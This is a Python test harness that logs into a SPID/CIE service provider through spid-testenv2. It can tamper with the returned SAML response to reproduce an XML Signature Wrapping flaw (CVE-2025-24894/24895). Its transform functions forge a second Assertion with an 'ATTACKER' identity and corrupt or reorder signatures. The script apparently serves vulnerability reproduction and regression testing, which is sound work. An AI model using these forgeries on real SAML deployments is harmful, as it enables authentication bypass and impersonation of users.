"""SPID/CIE browser driver: SP-initiated POST SSO against spid-testenv2, with optional response transforms.
Observes application-level outcome (did /loggedin show the user). Optional --proxy routes through MSC Logger.
Transforms:
  none          conforming: testenv2 signs assertion+message with the trusted IdP key
  wrap          XML Signature Wrapping: keep the genuine trusted signature as the FIRST ds:Signature, duplicate the
                assertion into a forged copy (altered fiscalNumber/NameID) carrying a second (invalid) signature; the
                vulnerable SP validates only the first signature, the fixed SP validates all.
Usage: spid_browser.py [--proxy URL] --idp http://localhost:8088 --sso /sso --sp https://localhost:5001 \
       --login "/home/login?idpname=SpidSpTest" --acs /signin-spid --app /home/loggedin --transform none|wrap"""
import base64, html, os, re, sys, time, urllib.parse
from xml.dom import minidom
import requests
requests.packages.urllib3.disable_warnings()
a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
PROXY = opt('--proxy'); IDP = opt('--idp'); SSO = opt('--sso', '/sso'); SP = opt('--sp')
LOGIN = opt('--login'); ACS = opt('--acs', '/signin-spid'); APP = opt('--app', '/home/loggedin')
USER = opt('--user', 'test'); PWD = opt('--pwd', 'test'); T = opt('--transform', 'none')
s = requests.Session(); s.verify = False
if PROXY: s.proxies = {'http': PROXY, 'https': PROXY}
A = 'urn:oasis:names:tc:SAML:2.0:assertion'; DS = 'http://www.w3.org/2000/09/xmldsig#'

def post(url, data=None, hops=12):
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=60); data = None
        loc = r.headers.get('Location'); print(f'  {r.status_code} {r.request.method} {urllib.parse.urlparse(url).path}')
        if not loc: return r
        url = urllib.parse.urljoin(url, loc)
    return r

def fields(body):
    return {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"', body, re.I)}

def form_action(body):
    m = re.search(r'<form[^>]*action="([^"]*)"', body, re.I); return html.unescape(m.group(1)) if m else None

def child_sig(el):
    return [c for c in el.childNodes if c.nodeType == 1 and c.namespaceURI == DS and c.localName == 'Signature']

def corrupt_sig(sig):
    for sv in sig.getElementsByTagNameNS(DS, 'SignatureValue'):
        if sv.firstChild: sv.firstChild.data = 'AAAA' + (sv.firstChild.data or '')[4:]

def t_append(d, resp):
    """Keep genuine Response+Assertion signatures; append a forged 2nd Assertion (altered identity)."""
    gen = [n for n in resp.childNodes if n.nodeType == 1 and n.localName == 'Assertion'][0]
    forged = gen.cloneNode(True)
    for nid in forged.getElementsByTagNameNS(A, 'NameID'):
        if nid.firstChild: nid.firstChild.data = 'ATTACKER'
    for av in forged.getElementsByTagNameNS(A, 'AttributeValue'):
        if av.firstChild and av.firstChild.nodeType == 3: av.firstChild.data = 'ATTACKER'
    resp.appendChild(forged)

def t_reorder(d, resp):
    """Make the valid Assertion signature the first ds:Signature and invalidate (keep present) the Response signature:
    the vulnerable SP checks only the first signature (valid) and accepts; the fixed SP checks every signature and
    rejects the invalid Response signature."""
    for rsig in child_sig(resp):
        resp.removeChild(rsig); corrupt_sig(rsig); resp.appendChild(rsig)

def t_ext(d, resp):
    """lightsaml-style wrapping: move the genuine (signed) Assertion into samlp:Extensions and put a forged copy
    (altered identity, carrying the cloned genuine Assertion signature) as the Assertion child."""
    P = 'urn:oasis:names:tc:SAML:2.0:protocol'
    gen = [n for n in resp.childNodes if n.nodeType == 1 and n.localName == 'Assertion'][0]
    forged = gen.cloneNode(True)
    for nid in forged.getElementsByTagNameNS(A, 'NameID'):
        if nid.firstChild: nid.firstChild.data = 'ATTACKER'
    resp.replaceChild(forged, gen)
    ext = d.createElementNS(P, (resp.prefix + ':' if resp.prefix else '') + 'Extensions')
    ext.appendChild(gen)
    resp.insertBefore(ext, resp.firstChild.nextSibling)

def t_xsw(d, resp):
    """Signature-wrapping that the vulnerable SP accepts and that violates C22 (two Assertions):
    - the genuine Assertion G (with its valid, trusted signature) is kept FIRST, so it is the first ds:Signature the
      vulnerable SP validates (nodeList[0]) and the one it consumes (checks 1,3,4 satisfied);
    - a forged second Assertion F (altered identity, its cloned signature corrupted -> invalid) is appended;
    - the Response-level signature is corrupted and moved last, so it is not the first ds:Signature.
    The vulnerable SP (verify first signature only) accepts; the fixed SP (verify every signature) rejects F's and the
    Response's invalid signatures. The Response now holds two Assertions, so C22 is violated."""
    gen = [n for n in resp.childNodes if n.nodeType == 1 and n.localName == 'Assertion'][0]
    forged = gen.cloneNode(True)
    # give the forged Assertion a distinct ID so it does not collide with the genuine Assertion's ID (a duplicate ID
    # would break reference resolution of the genuine signature the vulnerable SP validates)
    if forged.getAttribute('ID'): forged.setAttribute('ID', 'forged_' + forged.getAttribute('ID'))
    # F is a structural duplicate of the genuine Assertion with its signature corrupted (invalid). Its content is left
    # intact so that, whichever Assertion the SP consumes, attribute/subject validation passes and acceptance depends
    # only on the signature check -- the behaviour the CVE is about. The injected invalid signature is what the fixed
    # VerifyAllSignatures rejects; the extra Assertion is what the checker's C22 flags.
    for s in forged.getElementsByTagNameNS(DS, 'Signature'): corrupt_sig(s)   # F's signature invalid
    nxt = gen.nextSibling
    if nxt: resp.insertBefore(forged, nxt)
    else: resp.appendChild(forged)
    for rsig in child_sig(resp):            # Response signature corrupted and moved last
        resp.removeChild(rsig); corrupt_sig(rsig); resp.appendChild(rsig)

TRANSFORMS = {'append': t_append, 'reorder': t_reorder, 'ext': t_ext, 'xsw': t_xsw}

def wrap(xml):
    """XML Signature Wrapping matching CVE-2025-24894/24895 (3.3.0 verifies only the first ds:Signature it finds):
    drop the Response-level signature, keep the genuine Assertion with its valid (trusted) signature FIRST, and add a
    forged second Assertion (altered identity) carrying its own now-invalid signature. The vulnerable SP validates only
    the first (genuine, trusted) signature and accepts; the fixed SP validates every signature and rejects the forged
    one. The Response then holds two Assertions, so C22 (one Assertion + a valid trusted signature) is violated."""
    d = minidom.parseString(xml); resp = d.documentElement
    # remove the Response-level signature (direct child of Response) so the first ds:Signature is the assertion's
    for n in [c for c in resp.childNodes if c.nodeType == 1 and c.namespaceURI == DS and c.localName == 'Signature']:
        resp.removeChild(n)
    assertions = [n for n in resp.childNodes if n.nodeType == 1 and n.localName == 'Assertion']
    gen = assertions[0]
    forged = gen.cloneNode(True)
    for nid in forged.getElementsByTagNameNS(A, 'NameID'):
        if nid.firstChild: nid.firstChild.data = 'ATTACKER-' + (nid.firstChild.data or '')
    for av in forged.getElementsByTagNameNS(A, 'AttributeValue'):
        if av.firstChild and av.firstChild.nodeType == 3: av.firstChild.data = 'ATTACKER'
    gen_next = gen.nextSibling
    if gen_next: resp.insertBefore(forged, gen_next)
    else: resp.appendChild(forged)
    return d.toxml()

# 1. SP challenge -> AuthnRequest auto-post form to IdP
r = post(SP + LOGIN)
act = form_action(r.text); f = fields(r.text)
assert act and 'SAMLRequest' in f, 'no AuthnRequest form from SP: ' + r.text[:300]
print('  AuthnRequest -> ' + act)
# spid-testenv2 stamps the assertion IssueInstant truncated to whole seconds; the SP rejects an assertion issued
# (apparently) before its AuthnRequest. Wait so the IdP response falls in a later second than the request.
time.sleep(float(opt('--delay', '1.3')))
# 2. POST AuthnRequest to IdP /sso  (follows redirect to /login)
r = post(act, {'SAMLRequest': f['SAMLRequest'], **({'RelayState': f['RelayState']} if 'RelayState' in f else {})})
# now at IdP login form
lf = fields(r.text); lact = form_action(r.text) or (IDP + '/login')
form = {k: v for k, v in lf.items()}
form.update({'username': USER, 'password': PWD, 'confirm': 'Confirm', 'sign_assertion': '1', 'sign_message': '1'})
# 3. submit credentials -> make_response page (show_response_options) -> /continue-response -> SAMLResponse form
r = post(urllib.parse.urljoin(IDP + '/', lact), form)
if '/continue-response' in r.text:
    cf = fields(r.text)
    r = post(IDP + '/continue-response', {'request_key': cf.get('request_key', ''), 'confirm': 'Confirm'})
act2 = form_action(r.text); rf = fields(r.text)
if not (act2 and 'SAMLResponse' in rf):
    print('LOGIN-FORM-RESULT:', r.status_code, r.text[:500]); sys.exit('no SAMLResponse from IdP')
resp_xml = base64.b64decode(rf['SAMLResponse']).decode()
open(os.path.join(os.environ.get('MSC_SPIDCIE_BASE', '.'), 'last_response.xml'), 'w').write(resp_xml)
n_assert = resp_xml.count('<saml:Assertion') + resp_xml.count(':Assertion ') if False else len(re.findall(r'<\w*:?Assertion\b', resp_xml))
n_sig = len(re.findall(r'<\w*:?Signature\b', resp_xml))
print(f'  genuine SAMLResponse: assertions~{n_assert} signatures~{n_sig} -> {act2}')
if T in TRANSFORMS:
    d = minidom.parseString(resp_xml); TRANSFORMS[T](d, d.documentElement); resp_xml = d.toxml()
    n_assert2 = len(re.findall(r'<\w*:?Assertion\b', resp_xml)); n_sig2 = len(re.findall(r'<\w*:?Signature\b', resp_xml))
    print(f'  [{T}] SAMLResponse: assertions~{n_assert2} signatures~{n_sig2}')
    rf['SAMLResponse'] = base64.b64encode(resp_xml.encode()).decode()
elif T == 'wrap':
    resp_xml = wrap(resp_xml); rf['SAMLResponse'] = base64.b64encode(resp_xml.encode()).decode()
# 4. POST SAMLResponse to SP ACS, following the SP's own redirects. The SP redirects the browser to the application
# (/home/loggedin) only if it ACCEPTS the Response; on rejection it returns an error and there is no app access. So the
# application-access event (T4) is observed through the proxy only when the SP accepted the Response (as in lightsaml).
r = post(act2, {k: v for k, v in rf.items()})
body = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text)).strip()
landed = urllib.parse.urlparse(r.url).path if hasattr(r, 'url') else ''
m = re.search(r'Hey\s+(\S+)\s+you are loggedin', body)
who = m.group(1) if m else ''
authed = bool(who)   # the app renders the identity claim ("Hey <id> you are loggedin") only when authenticated
print(f'outcome: acs_final={r.status_code} landed={landed} authenticated={authed} who="{who}" :: {body[:110]}')
